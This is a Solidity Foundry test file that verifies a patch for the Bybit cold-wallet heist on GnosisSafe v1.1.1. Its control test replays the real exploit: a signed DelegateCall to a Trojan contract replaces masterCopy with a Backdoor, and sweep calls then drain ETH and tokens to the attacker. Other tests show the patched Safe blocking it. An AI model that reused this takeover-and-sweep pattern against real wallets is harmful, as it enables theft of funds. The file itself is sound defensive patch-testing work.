// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Bybit cold-wallet heist (Feb 2025).
//
// The fix (patch/fix.diff): GnosisSafe v1.1.1 execTransaction() refuses an
// Operation.DelegateCall unless `to` is the canonical v1.1.1 MultiSend library
// (revert "This call is restricted"), the check of Safe's own
// DelegateCallTransactionGuard inlined because v1.1.1 has no guard hook.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/GnosisSafe.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the
// same code the EVM Playground runs in "Patched" mode. It is etched over the Safe
// v1.1.1 singleton that the Bybit cold wallet proxy delegates to.
//
// Run offline: _shared/run_poc.sh 2025-02-Bybit_exp --match-path test/Bybit_patch.sol -vv

interface ISafe {
    function execTransaction(
        address to,
        uint256 value,
        bytes calldata data,
        uint8 operation,
        uint256 safeTxGas,
        uint256 baseGas,
        uint256 gasPrice,
        address gasToken,
        address payable refundReceiver,
        bytes calldata signatures
    ) external returns (bool);

    function getTransactionHash(
        address to,
        uint256 value,
        bytes calldata data,
        uint8 operation,
        uint256 safeTxGas,
        uint256 baseGas,
        uint256 gasPrice,
        address gasToken,
        address refundReceiver,
        uint256 _nonce
    ) external view returns (bytes32);

    function nonce() external view returns (uint256);
}

interface IBackdoor {
    function sweepETH(address destination) external;
    function sweepERC20(address token, address destination) external;
}

interface IProxyFactory {
    function createProxyWithNonce(address masterCopy, bytes memory initializer, uint256 saltNonce)
        external
        returns (address proxy);
}

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
}

contract BybitPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x34cfac646f301356faa8b21e94227e3583fe3f5f.hex";

    uint8 constant CALL = 0;
    uint8 constant DELEGATECALL = 1;

    address constant SAFE_SINGLETON = 0x34CfAC646f301356fAa8B21e94227e3583Fe3F5F; // GnosisSafe v1.1.1
    address constant SAFE_FACTORY = 0x76E2cFc1F5Fa8F6a5b3fC4c8F4788F0116861F9B; // ProxyFactory v1.1.1
    address constant MULTI_SEND = 0x8D29bE29923b68abfDD21e541b9374737B49cdAD; // MultiSend v1.1.1

    address constant COLD_WALLET = 0x1Db92e2EeBC8E0c075a02BeA49a2935BcD2dFCF4;
    address constant ATTACKER = 0x0fa09C3A328792253f8dee7116848723b72a6d2e;
    address constant TROJAN = 0x96221423681A6d52E184D440a8eFCEbB105C7242;
    address constant BACKDOOR = 0xbDd077f651EBe7f7b3cE16fe5F2b025BE2969516;
    address constant METH = 0xd5F7838F5C461fefF7FE49ea5ebaF7728bB0ADfa;
    address constant CMETH = 0xE6829d9a7eE3040e1276Fa75293Bde931859e8fA;
    address constant STETH = 0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84;

    // The three owner signatures over the malicious transaction, from test/Bybit_exp.sol.
    bytes constant SIGNATURES =
        hex"d0afef78a52fd504479dc2af3dc401334762cbd05609c7ac18db9ec5abf4a07a5cc09fc86efd3489707b89b0c729faed616459189cb50084f208d03b201b001f1f0f62ad358d6b319d3c1221d44456080068fe02ae5b1a39b4afb1e6721ca7f9903ac523a801533f265231cd35fc2dfddc3bd9a9563b51315cf9d5ff23dc6d2c221fdf9e4b878877a8dbeee951a4a31ddbf1d3b71e127d5eda44b4730030114baba52e06dd23da37cd2a07a6e84f9950db867374a0f77558f42adf4409bfd569673c1f";

    // Test owners for a fresh Safe (same keys as testFakeExploit in test/Bybit_exp.sol).
    uint256 constant KEY1 = 0x481823978ae08ec5f1793cd753c16f7887b56ae123dca7a4e799ffa6cd432a1e;
    uint256 constant KEY2 = 0x43cd2551585bcf96b2bc6ba97afcc2e0f3405b78c420a03b3d7a0f7fab5de249;
    uint256 constant KEY3 = 0x62ef4b669bbf0d728b538d790d995aeae4fda9503fdc275bda21bd07b9614fb6;

    // Runtime code of the canonical MultiSend v1.1.1 (eth_getCode at 0x8D29bE29…). The
    // sparse fork state does not hold it; its keccak256 is checked against the codeHash
    // published in safe-global/safe-deployments (src/assets/v1.1.1/multi_send.json).
    bytes32 constant MULTI_SEND_CODEHASH = 0xe4e9b4d4c1e3ff06cd51afe0b51eb1b22c0bab51eab38d428ee74540a5ff603e;
    bytes constant MULTI_SEND_CODE =
        hex"608060405234801561001057600080fd5b506004361061002b5760003560e01c80638d80ff0a14610030575b600080fd5b6100e96004803603602081101561004657600080fd5b810190808035906020019064010000000081111561006357600080fd5b82018360208201111561007557600080fd5b8035906020019184600183028401116401000000008311171561009757600080fd5b91908080601f016020809104026020016040519081016040528093929190818152602001838380828437600081840152601f19601f8201169050808301925050505050505091929192905050506100eb565b005b60405180807f6d756c746973656e642e67756172642e6279746573333200000000000000000081525060170190506040518091039020600054141561017b576040517f08c379a00000000000000000000000000000000000000000000000000000000081526004018080602001828103825260308152602001806102086030913960400191505060405180910390fd5b805160205b81811015610202578083015160f81c6001820184015160601c6015830185015160358401860151605585018701600085600081146101c557600181146101d5576101e0565b6000808585888a5af191506101e0565b6000808585895af491505b5060008114156101ef57600080fd5b8260550187019650505050505050610180565b50505056fe4d756c746953656e642073686f756c64206f6e6c792062652063616c6c6564207669612064656c656761746563616c6ca265627a7a7231582070e31d7e2b8deef68f8407778b9a272b991540a320ad488b6de31c17790f348a64736f6c634300050e0032";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 21_895_238 - 1);
        vm.label(SAFE_SINGLETON, "GnosisSafe v1.1.1");
        vm.label(COLD_WALLET, "Bybit cold wallet");
        vm.label(TROJAN, "Trojan");
        vm.label(BACKDOOR, "Backdoor");
        vm.label(ATTACKER, "Attacker");
    }

    function _applyPatch() internal {
        vm.etch(SAFE_SINGLETON, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _masterCopy(address safe) internal view returns (address) {
        return address(uint160(uint256(vm.load(safe, bytes32(0)))));
    }

    /// The signed transaction from the incident: DelegateCall Trojan.transfer(backdoor, 0).
    function _changeMasterCopy() internal {
        ISafe(COLD_WALLET).execTransaction(
            TROJAN,
            0,
            abi.encodeWithSignature("transfer(address,uint256)", BACKDOOR, 0),
            DELEGATECALL,
            45_746,
            0,
            0,
            address(0),
            payable(address(0)),
            SIGNATURES
        );
    }

    /// The attacker's four sweep calls, made with low-level calls so each result is
    /// observable. (In this sparse fork state cmETH's transfer reverts with "Token
    /// transfer failed", as in the PoC's own testExploit.)
    function _sweep() internal returns (bool okEth, bool okMeth, bool okCmeth, bool okSteth) {
        vm.startPrank(ATTACKER);
        (okEth,) = COLD_WALLET.call(abi.encodeCall(IBackdoor.sweepETH, (ATTACKER)));
        (okMeth,) = COLD_WALLET.call(abi.encodeCall(IBackdoor.sweepERC20, (METH, ATTACKER)));
        (okCmeth,) = COLD_WALLET.call(abi.encodeCall(IBackdoor.sweepERC20, (CMETH, ATTACKER)));
        (okSteth,) = COLD_WALLET.call(abi.encodeCall(IBackdoor.sweepERC20, (STETH, ATTACKER)));
        vm.stopPrank();
    }

    /// Control: on the original code the signed DelegateCall swaps masterCopy and the
    /// wallet is swept.
    function test_vulnerable_coldWalletDrained() public {
        uint256 walletEth = COLD_WALLET.balance;
        uint256 walletMeth = IERC20Min(METH).balanceOf(COLD_WALLET);
        uint256 attackerEth = ATTACKER.balance;
        _changeMasterCopy();
        assertEq(_masterCopy(COLD_WALLET), BACKDOOR, "masterCopy replaced by the Backdoor");
        (bool okEth, bool okMeth,,) = _sweep();
        assertTrue(okEth && okMeth, "Backdoor sweeps succeed");
        emit log_named_decimal_uint("vulnerable: attacker ETH gained", ATTACKER.balance - attackerEth, 18);
        emit log_named_decimal_uint("vulnerable: cold wallet mETH swept", walletMeth, 18);
        assertEq(ATTACKER.balance - attackerEth, walletEth, "all the wallet's ETH goes to the attacker");
        assertEq(COLD_WALLET.balance, 0, "cold wallet emptied of ETH");
        assertEq(IERC20Min(METH).balanceOf(COLD_WALLET), 0, "cold wallet emptied of mETH");
        assertGt(walletEth, 400_000 ether);
        assertGt(walletMeth, 7_999 ether);
    }

    /// The patched Safe: the same signed transaction reverts, masterCopy and every
    /// balance are unchanged, and the sweep calls reach no Backdoor.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 walletEth = COLD_WALLET.balance;
        uint256 walletMeth = IERC20Min(METH).balanceOf(COLD_WALLET);
        uint256 walletCmeth = IERC20Min(CMETH).balanceOf(COLD_WALLET);
        uint256 walletSteth = IERC20Min(STETH).balanceOf(COLD_WALLET);
        uint256 attackerEth = ATTACKER.balance;
        uint256 nonceBefore = ISafe(COLD_WALLET).nonce();

        vm.prank(ATTACKER);
        vm.expectRevert(bytes("This call is restricted"));
        _changeMasterCopy();

        assertEq(_masterCopy(COLD_WALLET), SAFE_SINGLETON, "masterCopy is still the Safe");
        assertEq(ISafe(COLD_WALLET).nonce(), nonceBefore, "nothing executed");

        // The sweep selectors now land in the real Safe's fallback, which moves nothing.
        _sweep();

        emit log_named_decimal_uint("patched: cold wallet ETH", COLD_WALLET.balance, 18);
        emit log_named_decimal_uint("patched: cold wallet mETH", IERC20Min(METH).balanceOf(COLD_WALLET), 18);
        assertEq(COLD_WALLET.balance, walletEth, "ETH stays in the cold wallet");
        assertEq(IERC20Min(METH).balanceOf(COLD_WALLET), walletMeth, "mETH stays");
        assertEq(IERC20Min(CMETH).balanceOf(COLD_WALLET), walletCmeth, "cmETH stays");
        assertEq(IERC20Min(STETH).balanceOf(COLD_WALLET), walletSteth, "stETH stays");
        assertEq(ATTACKER.balance, attackerEth, "attacker gains nothing");
    }

    // --- functionality on a fresh 2-of-3 Safe running the patched singleton ---------

    function _owners() internal pure returns (address[] memory owners) {
        owners = new address[](3);
        owners[0] = vm.addr(KEY1);
        owners[1] = vm.addr(KEY2);
        owners[2] = vm.addr(KEY3);
    }

    function _newSafe() internal returns (address safe) {
        bytes memory initializer = abi.encodeWithSignature(
            "setup(address[],uint256,address,bytes,address,address,uint256,address)",
            _owners(), 2, address(0), "", address(0), address(0), 0, address(0)
        );
        safe = IProxyFactory(SAFE_FACTORY).createProxyWithNonce(SAFE_SINGLETON, initializer, 1);
        vm.deal(safe, 10 ether);
    }

    /// Two owner signatures over the Safe tx hash, sorted by owner address.
    function _sign(bytes32 txHash) internal pure returns (bytes memory) {
        uint256 a = KEY1;
        uint256 b = KEY2;
        if (vm.addr(a) > vm.addr(b)) (a, b) = (b, a);
        (uint8 va, bytes32 ra, bytes32 sa) = vm.sign(a, txHash);
        (uint8 vb, bytes32 rb, bytes32 sb) = vm.sign(b, txHash);
        return abi.encodePacked(ra, sa, va, rb, sb, vb);
    }

    function _hash(address safe, address to, uint256 value, bytes memory data, uint8 op, uint256 n)
        internal
        view
        returns (bytes32)
    {
        return ISafe(safe).getTransactionHash(to, value, data, op, 0, 0, 0, address(0), address(0), n);
    }

    function _exec(address safe, address to, uint256 value, bytes memory data, uint8 op) internal returns (bool) {
        bytes memory sigs = _sign(_hash(safe, to, value, data, op, ISafe(safe).nonce()));
        return ISafe(safe).execTransaction(to, value, data, op, 0, 0, 0, address(0), payable(address(0)), sigs);
    }

    /// Owners can still move funds with an ordinary signed Call.
    function test_patched_ownerTransferStillWorks() public {
        _applyPatch();
        address safe = _newSafe();
        address bob = makeAddr("bob");
        assertTrue(_exec(safe, bob, 1 ether, "", CALL), "signed Call executes");
        assertEq(bob.balance, 1 ether, "bob paid");
        assertEq(safe.balance, 9 ether);
        assertEq(ISafe(safe).nonce(), 1);
    }

    /// DelegateCall to the MultiSend library (batched transactions) still works, while a
    /// correctly signed DelegateCall to any other contract is refused.
    function test_patched_multiSendStillWorksOtherDelegateCallsRefused() public {
        _applyPatch();
        vm.etch(MULTI_SEND, MULTI_SEND_CODE);
        assertEq(keccak256(MULTI_SEND.code), MULTI_SEND_CODEHASH, "real MultiSend v1.1.1 code");

        address safe = _newSafe();
        address bob = makeAddr("bob");
        address carol = makeAddr("carol");
        bytes memory batch = abi.encodePacked(
            abi.encodePacked(uint8(0), bob, uint256(1 ether), uint256(0)),
            abi.encodePacked(uint8(0), carol, uint256(2 ether), uint256(0))
        );
        assertTrue(
            _exec(safe, MULTI_SEND, 0, abi.encodeWithSignature("multiSend(bytes)", batch), DELEGATECALL),
            "MultiSend batch executes"
        );
        assertEq(bob.balance, 1 ether);
        assertEq(carol.balance, 2 ether);
        assertEq(_masterCopy(safe), SAFE_SINGLETON);

        // The incident's payload, correctly signed by this Safe's owners, is refused.
        PatchTestTrojan trojan = new PatchTestTrojan();
        bytes memory payload = abi.encodeWithSignature("transfer(address,uint256)", BACKDOOR, 0);
        bytes memory sigs = _sign(_hash(safe, address(trojan), 0, payload, DELEGATECALL, 1));
        vm.expectRevert(bytes("This call is restricted"));
        ISafe(safe).execTransaction(address(trojan), 0, payload, DELEGATECALL, 0, 0, 0, address(0), payable(address(0)), sigs);
        assertEq(_masterCopy(safe), SAFE_SINGLETON, "masterCopy unchanged");
        assertEq(ISafe(safe).nonce(), 1);
    }
}

/// Same as the Trojan in test/Bybit_exp.sol.
contract PatchTestTrojan {
    address public masterCopy;

    function transfer(address to, uint256) public {
        masterCopy = to;
    }
}
